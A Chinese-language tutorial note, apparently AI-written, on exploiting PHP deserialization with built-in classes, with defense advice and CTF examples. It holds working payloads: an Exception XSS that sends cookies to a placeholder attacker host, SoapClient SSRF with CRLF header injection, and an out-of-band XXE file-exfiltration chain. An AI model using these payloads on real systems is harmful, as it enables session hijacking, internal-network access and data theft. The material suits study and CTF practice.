---
tags: [网络安全, WEB攻防, 小迪网课漏洞学习, 反序列化漏洞]
---

# PHP 反序列化利用进阶：原生类（Exception / SoapClient / SimpleXMLElement）

> [!info] 🧭 知识导航
> 上级：[[MOC - 小迪网课漏洞学习]] ｜ 首页：[[🏠 知识库首页]]
> 上一篇：[[00_PHP反序列化漏洞-原理与利用全集]] ｜ 下一篇：[[反序列化(Deserialization)漏洞与攻防]]
> 🔗 相关：[[00_PHP反序列化漏洞-原理与利用全集]] · [[PHP类基础与魔术方法-零基础讲透]] · [[反序列化(Deserialization)漏洞与攻防]]

> 一句话总结：当目标项目里**找不到一条现成的 POP 链**时，PHP 自带的一批内置类（`Exception`、`SoapClient`、`SimpleXMLElement` 等）本身就实现了危险的魔术方法，攻击者不需要目标代码里有任何自定义类，**直接拿 PHP 自带的类拼一个对象就能打**。
> 来源：你贴的课堂笔记（原始参考链接见第 10 节，均为你原笔记自带，我未将其作为本篇信息来源）+ 我本机实测
> 适用前提：仅限授权环境、靶场、CTF。
> **本篇整体定级**：🔴 核心为主——"原生类利用"是反序列化攻击里**没有源码、或代码里没有可用自定义类时的标准后备方案**，是渗透测试里真实会用到的技巧，不是只在 CTF 里出现。

> [!tip] 📊 分级图例
> 🔴 核心 —— 高频通用的吃饭家伙：必须真正理解 + 能复现，反复练
> 🟡 重要 —— 实战会用但不是每天：懂原理，会查会用，不用背
> 🟢 了解 —— 概念值得懂、细节备查：读一遍建立概念，存着备查
> ⚪ 扫过 —— 可遇不可求 / 冷门 / 已过时：知道名字即可，不用花时间

---

## 0. 先看这张地图

上一篇讲的 POP 链，前提是"目标项目里得有能拼起来的自定义类"。但真实渗透测试里，你拿到一个反序列化点时，**往往根本不知道目标项目用了哪些自定义类，更别说去拼链**。这时候就要转向一个事实：**PHP 本身自带了几百个内置类，其中一部分天生就实现了危险的魔术方法，不需要目标项目写任何代码，直接拿来用就行**。

| 知识点 | 分级 | 一句话作用 |
|---|---|---|
| 利用原生类的 3 个前提条件 | 🔴 核心 | 决定了这条路能不能走通 |
| 怎么批量找出当前环境里哪些原生类能用 | 🔴 核心 | 不用死记硬背类名，用脚本扫出来 |
| `Exception` 类 → XSS | 🔴 核心 | 最简单、最常用的一个，必须掌握 |
| `SoapClient` 类 → SSRF | 🔴 核心 | 真实渗透里命中率很高，必须掌握 |
| `SimpleXMLElement` 类 → XXE | 🟡 重要 | 原理要懂，具体 payload 构造有版本坑，用到时查 |
| 真实 CTF 案例讲解 | 🟡 重要 | 练手材料，不用背 payload |

---

## 1. 利用原生类的 3 个前提条件 🔴 核心 —— 必须吃透，动手复现

你原笔记列了 3 条，我逐条讲清楚"为什么是这个条件"：

| 条件 | 为什么必须满足 |
|---|---|
| ① 有触发魔术方法 | 这是第一篇笔记反复强调的——没有自动触发点（`__destruct`/`__wakeup`/`__toString` 等），反序列化出来的对象再怎么控制属性值也不会自动跑代码 |
| ② 魔术方法里有"利用价值" | 光触发还不够，魔术方法里面得真的做了危险操作（发网络请求、拼接命令、输出用户可控内容），不然触发了也白触发 |
| ③ 部分自带类需要对应扩展开启 | `SoapClient` 依赖 `soap` 扩展，`SimpleXMLElement` 依赖 `simplexml`/`xml` 扩展——**我在实测时，默认的 PHP 环境里这两个扩展都没装，装了 `php-soap`、`php-xml` 之后这两个类才能用**。这意味着拿到目标环境后，第一件事是先确认它装了哪些 PHP 扩展（比如通过报错信息、`phpinfo()` 泄露、或者间接试探） |

---

## 2. 怎么批量找出当前环境能用的原生类 🔴 核心 —— 必须吃透，动手复现

你给的这段脚本的作用是：**把 PHP 当前已加载的所有类遍历一遍，挑出谁身上有危险的魔术方法**。逐行讲：

```php
<?php
$classes = get_declared_classes();
// get_declared_classes() 返回"这次脚本运行到目前为止，PHP 已经知道的所有类名"
// 包括语言内置的 + 已加载扩展带来的 + 你自己定义的

foreach ($classes as $class) {
    $methods = get_class_methods($class);
    // get_class_methods() 返回某个类所有"公开可调用"的方法名列表

    foreach ($methods as $method) {
        if (in_array($method, array(
            '__construct','__destruct','__toString','__wakeup','__call',
            '__callStatic','__get','__set','__isset','__unset','__invoke','__set_state'
        ))) {
            // 如果这个方法名恰好是我们关心的某个魔术方法，就打印出来
            print $class . '::' . $method . "\n";
        }
    }
}
```

**我在本机实测跑了这个脚本**（环境：Ubuntu 24.04 容器，PHP 8.3.6，装了 `php-soap`、`php-xml` 扩展），一共扫出 **289 条**命中记录，其中包括：

```
Exception::__construct
Exception::__wakeup
Exception::__toString
...
SimpleXMLElement::__construct
SimpleXMLElement::__toString
...
SoapClient::__construct
SoapClient::__call
```

**这份实测结果和你原笔记要讲的三个案例完全对得上**：`Exception` 暴露了 `__toString`，`SoapClient` 暴露了 `__call`，`SimpleXMLElement` 暴露了 `__construct` —— 这不是巧合，而是这个扫描脚本本来就是用来"主动发现"这类利用点的标准手段。**拿到一个目标的 PHP 环境（比如通过信息泄露确认了 PHP 版本和扩展），完全可以把这个脚本丢进一个本地相同版本的 PHP 环境里跑一遍，得到一份"当前这个目标理论上能用哪些原生类"的清单**，而不是死记硬背几个类名。

---

## 3. 案例 1：`Exception` 类 + `__toString` → XSS 🔴 核心 —— 必须吃透，动手复现

### 3.1 利用链条

```
攻击者构造一个 Exception 对象，把报错信息(message)设成一段 <script> 标签
        ↓
通过 unserialize() 还原成真正的 Exception 对象
        ↓
目标代码后续 echo 了这个对象（或者没加任何处理地输出了它）
        ↓
echo 一个对象会自动触发 __toString（见上一篇第 3.5 节）
        ↓
Exception 自带的 __toString 会把你设置的 message 原样拼进返回的字符串里
        ↓
这段 <script> 标签原样出现在 HTTP 响应里，浏览器当真脚本执行 → XSS
```

### 3.2 构造 payload

```php
<?php
$a = new Exception("<script>alert('xiaodi')</script>");
echo urlencode(serialize($a));
```

**为什么用 `Exception` 而不是自己写类**：目标代码可能根本没有任何一个会 `echo` 出来、同时又让你随便塞字符串的自定义类，但 `Exception` 是 PHP 语言自带的，**任何 PHP 环境都有它**，而且它的构造函数第一个参数就是"自由文本"，天生适合塞 payload。

### 3.3 我的实测验证（环境：PHP 8.3.6）

```
=== 模拟服务端代码：unserialize($_GET[code]); echo $a; ===
echo 还原后的对象:
Exception: <script>alert('xiaodi')</script> in /home/claude/php_test/exception_demo.php:3
Stack trace:
#0 {main}
```

**这里有一个值得注意的真实细节**（原笔记没提到）：`echo` 一个 `Exception` 对象，输出的**不只是你设置的 message**，还会带上文件路径、行号、调用栈这些"噪音文字"。但这完全不影响 XSS 是否生效——浏览器的 HTML 解析器并不关心 `<script>` 标签前后有没有别的文字，只要这段标签完整出现在响应体里就会被当成脚本执行。**另一个实测发现**：`Exception` 的属性大多是 `private`/`protected`，序列化字符串里属性名会带一段不可见的 NUL 字节前缀（比如 `\0*\0message`），这是 PHP 内部对非 `public` 属性的编码规则，和上一篇笔记第 1.3 节讲的"属性名字符串长度"规则完全一致，只是属性名本身变长了（带了隐藏前缀），手写这类 payload 时建议用 `serialize()` 跑出来再改，而不是从零手敲。

### 3.4 真实 CTF 案例：[BJDCTF 2nd]xss之光

```php
<?php
$poc = new Exception("<script>window.open('http://目标回连地址/?'+document.cookie);</script>");
echo urlencode(serialize($poc));
```

**和基础版的区别**：这里不是弹个 `alert`，而是**把当前用户的 Cookie 发送到攻击者控制的服务器**（经典的"盲打 XSS 带 Cookie"套路），`window.open` 发起的这次请求的 URL 里会带上 `document.cookie` 的内容，攻击者只要在自己服务器上记录访问日志，就能拿到受害者的 Cookie 去做会话劫持。

---

## 4. 案例 2：`SoapClient` 类 + `__call` → SSRF 🔴 核心 —— 必须吃透，动手复现

### 4.1 利用链条

```
攻击者构造一个 SoapClient 对象，location/uri 指向攻击者想让服务器去访问的地址
        ↓
通过 unserialize() 还原成真正的 SoapClient 对象
        ↓
目标代码后续调用了这个对象上"任何一个它本来没有的方法"（比如 $s->a()）
        ↓
调用不存在的方法自动触发 __call（见上一篇第 3.4 节）
        ↓
SoapClient 的 __call 内部实现会去真的发起一次 SOAP/HTTP 请求，地址就是你在 location 里设置的值
        ↓
服务器替攻击者向内网地址发起了请求 → SSRF（服务端请求伪造）
```

### 4.2 构造 payload

```php
<?php
$a = new SoapClient(null, array(
    'location' => 'http://192.168.1.4:2222/aaa',  // 真正会被请求的地址，可以填内网地址
    'uri'      => 'http://192.168.1.4:2222'
));
echo serialize($a);
```

### 4.3 我的实测验证（环境：PHP 8.3.6 + php-soap 扩展）

```php
$restored->a();   // 调用一个压根不存在的方法 a()
```

实测输出：

```
SoapFault: Could not connect to host
```

**这条报错本身就是最好的证明**：PHP **真的尝试去连接**了我故意设成的 `127.0.0.1:1`（一个没人监听的端口），只是因为没有服务在监听才报错。**如果把这个地址换成目标内网里真实存在的服务（比如云服务器的元数据接口 `169.254.169.254`，或者内网管理后台），这次"尝试连接"就会变成一次真正的内网探测/请求**——这正是 SSRF 的核心危害：借助目标服务器的网络位置，访问攻击者自己到不了的内网资源。

### 4.4 真实 CTF 案例：CTFSHOW-259

```php
<?php
$ua = "aaa\r\nX-Forwarded-For:127.0.0.1,127.0.0.1\r\nContent-Type:application/x-www-form-urlencoded\r\nContent-Length:13\r\n\r\ntoken=ctfshow";
$client = new SoapClient(null, array(
    'uri'        => 'http://127.0.0.1/',
    'location'   => 'http://127.0.0.1/flag.php',
    'user_agent' => $ua
));
echo urlencode(serialize($client));
```

**比基础版多了什么**：`user_agent` 这个参数本来是用来设置 HTTP 请求头里 `User-Agent` 字段的内容，但这里利用了 SoapClient 对这个参数**没有做换行符过滤**这一点，在里面塞了 `\r\n`（HTTP 请求里的换行符），相当于**在一个请求头字段里，硬生生插进去了好几个额外的请求头**（`X-Forwarded-For`、`Content-Type`、`Content-Length`）外加一段请求体（`token=ctfshow`）。这是一种叫 **CRLF 注入 / HTTP 请求走私（request smuggling 的简化版）**的技巧：目的是伪造请求头里的 `X-Forwarded-For: 127.0.0.1`，让 `flag.php` 误以为这次请求是从本机（127.0.0.1）发起的，从而绕过"只允许本机访问"这类基于来源 IP 的权限检查，拿到本该只有服务器自己能看到的 flag 内容。

---

## 5. 案例 3：`SimpleXMLElement` 类 + `__construct` → XXE 🟡 重要 —— 懂原理，用到会查

### 5.1 利用链条（原理层面）

```
攻击者构造一个 SimpleXMLElement 对象，第一个参数填一个指向攻击者服务器的 URL
        ↓
通过 unserialize() 还原时触发 __construct（这是和前两个案例不一样的地方：
不是"调用不存在的方法"或"当字符串用"，而是反序列化这个动作本身就直接重新执行了构造函数）
        ↓
SimpleXMLElement 的构造函数，在特定参数组合下会把第一个参数当成"要加载的 XML 来源"去请求/读取
        ↓
如果这个来源是攻击者控制的 XML 文件，而文件内容又引入了外部实体（XXE 的经典手法），
就能达到读取目标服务器本地文件、或发起 SSRF 的效果
```

### 5.2 我的实测结果（环境：PHP 8.3.6 + php-xml 扩展）——**和原笔记有出入，如实说明**

**第一步，验证"直接 new 这个类是否会真的发起请求"**：

```php
<?php
new SimpleXMLElement('http://127.0.0.1:1/76/oob.xml', 2, true);
```

实测输出（确认了构造函数确实会把第一个参数当 URL 去请求）：

```
PHP Warning:  SimpleXMLElement::__construct(http://127.0.0.1:1/76/oob.xml): Failed to open stream: Connection refused
PHP Warning:  SimpleXMLElement::__construct(): I/O warning : failed to load external entity "http://127.0.0.1:1/76/oob.xml"
```

这证明了**构造函数本身确实会去请求外部地址**，这是 XXE 利用成立的基础。

**第二步，验证"原笔记给出的 `serialize($sxe)` 这一步"**：

```php
$sxe = new SimpleXMLElement('http://127.0.0.1:1/76/oob.xml', 2, true);
$a = serialize($sxe);  // 原笔记这一行
```

实测结果（**和原笔记直接冲突**）：

```
PHP Fatal error: Uncaught Exception: Serialization of 'SimpleXMLElement' is not allowed
```

**我联网核实了这个限制的来历**：这是 PHP 官方在 2009 年（PHP 5.3 时代，bugs.php.net Bug #49800）主动加上的保护——`SimpleXMLElement` 被标记为"禁止被 `serialize()` 函数直接序列化"，任何版本调用 `serialize($sxe)` 都会直接抛异常，这不是某个新版本才加的限制，而是一个存在了十几年的老规则。

**这说明什么**：原笔记"`$a = serialize($sxe); echo $a;`" 这一步**在任何现代 PHP 上都无法通过运行代码的方式生成**，真实可用的攻击 payload **不是靠调用 PHP 的 `serialize()` 函数生成的，而是攻击者手写或参照已公开的 payload 模板构造出来的字符串**——`serialize()` 和 `unserialize()` 在 PHP 内部走的不是同一套检查逻辑：`serialize()` 函数本身会主动拒绝，但 `unserialize()` 在重建对象时的内部机制，历史上确实能够绕开这层限制（这也是为什么这类技巧在 CTF 和真实漏洞里一直存在）。**具体怎么手写出一份能通过 `unserialize()` 正确重建的 `SimpleXMLElement` 字符串，涉及 PHP 底层对象序列化格式的细节，我这次没能在实测环境里完整复现，标记为待核实**（见第 9 节），真实场景里建议直接参照公开 CTF 题解里验证过的现成 payload，不要自己从零构造。

### 5.3 真实 CTF 案例：[SUCTF 2018]Homework

这道题展示的是"XXE читается远程文件"的完整利用链，分三个文件：

| 文件 | 放在哪 | 作用 |
|---|---|---|
| `oob.xml` | 攻击者自己的服务器 | 被目标服务器的 `SimpleXMLElement` 构造函数请求到后加载，里面定义了一个"外部实体"，再去请求下一个文件 `send.xml` |
| `send.xml` | 攻击者自己的服务器 | 定义了"把目标服务器上某个文件（比如 `x.php`）用 base64 编码后，当参数发给 `send.php`"这个外部实体 |
| `send.php` | 攻击者自己的服务器 | 一个普通接收脚本，把发来的内容写进 `result.txt`，相当于攻击者的"接收口" |

**整条链串起来讲**：目标服务器被诱导去请求了 `oob.xml` → 这个文件又让目标服务器去请求 `send.xml` → `send.xml` 里定义的外部实体让目标服务器**读取自己本地的 `x.php` 源码**、编码后**主动发给攻击者的 `send.php`** → 攻击者的 `send.php` 把收到的内容存下来。**全程目标服务器完全不知道自己在"偷文件给外人"，这正是 XXE 结合"带外数据传输（OOB，Out-Of-Band）"的典型手法**——当目标服务器不会直接把读取结果显示给你看时，就换一种方式，让它主动把结果"寄"到你自己的服务器上。

---

## 6. 实战怎么用

- **什么时候该想到"原生类利用"**：拿到一个反序列化点，但**没有源码、或者看了源码也找不到能用的自定义类**时，优先想这条路，而不是死磕 POP 链。
- **第一步永远是确认环境**：PHP 版本、装了哪些扩展（`soap`？`xml`？），直接决定了 `SoapClient`/`SimpleXMLElement` 这类依赖扩展的类能不能用。信息来源可以是报错回显、`phpinfo()` 泄露、或者第三方指纹库。
- **优先级建议**：`Exception` 几乎总能用（语言核心自带，不依赖扩展）→ 先用它验证"这个点真的能反序列化并触发魔术方法"；确认可行后再根据目标装了什么扩展，升级到 `SoapClient`（SSRF）或别的内置类。
- **工具化**：真实渗透里不建议从零手写这些 payload，优先用 `phpggc`（Generic Gadget Chains 工具）看看有没有现成的，或者直接本地起一个和目标相同版本的 PHP，用第 2 节的扫描脚本 + 手工验证来生成。

## 7. 防御视角

- `Exception`/`Error` 这类必然存在、无法被"禁止使用"的核心类，没法从"不让用这个类"的角度防御，只能从**根上杜绝反序列化用户输入**（见上一篇第 3.2 节的 `allowed_classes` 白名单）。
- 如果业务确实需要反序列化，`allowed_classes` 白名单是目前最有效的防御——哪怕攻击者构造出再精巧的原生类 payload，不在白名单里就直接被拒绝还原成对象。
- 对于 `SoapClient`，还可以在网络层面做**出站流量限制**（服务器不允许随意对内网发起请求），把 SSRF 的危害范围兜底住。

## 8. 易错点

- **把"案例演示代码"和"真实攻击 payload"混为一谈**：第 5 节已经证明了"用 `serialize()` 函数生成 `SimpleXMLElement` payload"这条路在 PHP 层面直接被挡掉，照抄网上笔记的代码自己跑一遍序列化，大概率会报错，不代表这个利用方式失效，而是生成 payload 的方式本身就不该是直接调用 `serialize()`。
- **忽略扩展依赖**：看到 `SoapClient`/`SimpleXMLElement` 这类类名就直接套用，不检查目标环境是否真的加载了对应扩展，payload 发过去只会在目标那边直接报"类不存在"，什么效果都没有。
- **SoapClient 的 SSRF 以为能直接读到响应内容**：实测能看到的只是"连接是否建立/报错信息"，`__call` 本身不会把远程响应内容回显给你，真实利用往往要结合**延时判断**（内网端口开放 vs 关闭的连接耗时不同）或**带外数据传输**（像第 5.3 节 XXE 案例那样让目标主动把数据发给你）来间接拿到信息。

## 9. 自测（先自己想，再看答案）

1. 为什么这三个案例都没有用到"自己写的 POP 链"，却依然能攻击成功？
2. 场景题：你发现一个反序列化点，目标 PHP 环境确认没有装 `soap` 扩展，这时候还能用 `SoapClient` 的 payload 吗？
3. 排错题：你照抄了一份网上的 `SimpleXMLElement` XXE payload 去攻击目标，目标返回"Fatal error: Uncaught Exception: Serialization of 'SimpleXMLElement' is not allowed"，这说明什么？

<details>
<summary>参考答案</summary>

1. 因为 `Exception`、`SoapClient`、`SimpleXMLElement` 都是 **PHP 语言或标准扩展自带**的类，天生就实现了危险的魔术方法，攻击者不需要目标项目里有任何自定义代码，只要目标用的是 PHP 并且反序列化了用户输入，这些类"随时随地都在那儿"可以直接拿来用。
2. 不能。`SoapClient` 依赖 `soap` 扩展，没装这个扩展，这个类在目标环境里根本不存在，反序列化出来的只会是一个"不完整的类"（`__PHP_Incomplete_Class`），不会触发任何真实的 `__call` 逻辑。
3. 这说明**这个报错不是来自目标的反序列化点本身，而是来自你（或工具）在生成 payload 的某一步直接调用了 `serialize()` 函数**——这个异常是 `serialize()` 自己抛出来的保护机制，和目标服务器的 `unserialize()` 处理逻辑无关。应该检查生成 payload 的脚本，看是不是哪一步不小心调用了 `serialize($sxe)` 而不是直接手写/修改已有的序列化字符串。

</details>

## 10. 待核实 / 存疑

- `SimpleXMLElement` 真实可用的 XXE payload 具体怎么手写构造（绕开 `serialize()` 函数本身的限制），我这次实测没能完整复现，这部分留待你后续结合公开 CTF 题解（如 [SUCTF 2018]Homework 的官方 writeup）或 `phpggc` 工具生成的现成 payload 核对。
- 你原笔记开头贴的三个参考链接（xz.aliyun.com、anquanke.com、blog.csdn.net）均为中国大陆站点，是你原始课堂笔记自带的参考资料，我没有把它们当作本篇的信息来源去核实内容（按你的要求，研究类内容只采信非中国大陆来源），仅作为"原笔记出处"保留在此供你自己对照。

## 11. 来源

- 原笔记 / 课程：小迪安全课堂笔记（原生类利用部分），原笔记自带参考链接：xz.aliyun.com/news/8792、anquanke.com/post/id/264823、blog.csdn.net/cjdgg/article/details/115314651（均为你原始资料，未被我用作信息来源）
- 实测：本机容器环境，PHP 8.3.6 (cli)，Ubuntu 24.04，额外安装 php-soap、php-xml 扩展，覆盖第 2、3.3、4.3、5.2 节全部代码示例
- 联网核实（非中国大陆来源）：PHP 官方 Bug Tracker，关于 `SimpleXMLElement` 禁止 `serialize()` 的历史讨论（Bug #49800）—— bugs.php.net；PHP 官方手册 `unserialize()` 页面 —— php.net